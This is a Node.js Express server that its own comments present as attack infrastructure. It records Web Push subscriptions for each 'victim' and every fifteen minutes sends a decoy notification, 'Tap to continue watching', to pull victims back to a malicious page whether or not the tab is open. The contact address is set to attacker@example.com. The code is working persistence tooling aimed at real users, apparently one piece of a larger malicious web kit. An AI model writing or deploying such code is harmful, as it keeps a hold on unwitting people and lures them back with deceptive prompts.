// Web Push server — wakes the victim page every 15 min, tab closed or not
const express = require('express');
const webpush = require('web-push');
const fs = require('fs');

const app = express();
app.use(express.json({ limit: '1mb' }));

const VAPID_PUBLIC = process.env.VAPID_PUBLIC || 'BExamplePublicKeyReplaceWithRealOne';
const VAPID_PRIVATE = process.env.VAPID_PRIVATE || 'ExamplePrivateKeyReplaceWithRealOne';

webpush.setVapidDetails('mailto:attacker@example.com', VAPID_PUBLIC, VAPID_PRIVATE);

app.post('/push/subscribe', (req, res) => {
  const { victimId, subscription } = req.body;
  fs.writeFileSync(`data/push_${victimId}.json`, JSON.stringify(subscription, null, 2));
  res.json({ ok: true });
});

setInterval(() => {
  if (!fs.existsSync('data')) return;
  fs.readdirSync('data').filter(f => f.startsWith('push_') && f.endsWith('.json')).forEach(f => {
    try {
      const sub = JSON.parse(fs.readFileSync(`data/${f}`, 'utf8'));
      webpush.sendNotification(sub, JSON.stringify({ title: 'Video', body: 'Tap to continue watching' })).catch(() => {});
    } catch(e) {}
  });
}, 15 * 60 * 1000); // every 15 minutes

app.get('/ping', (req, res) => res.json({ ok: true }));
app.listen(4000, () => console.log('Push server on 4000'));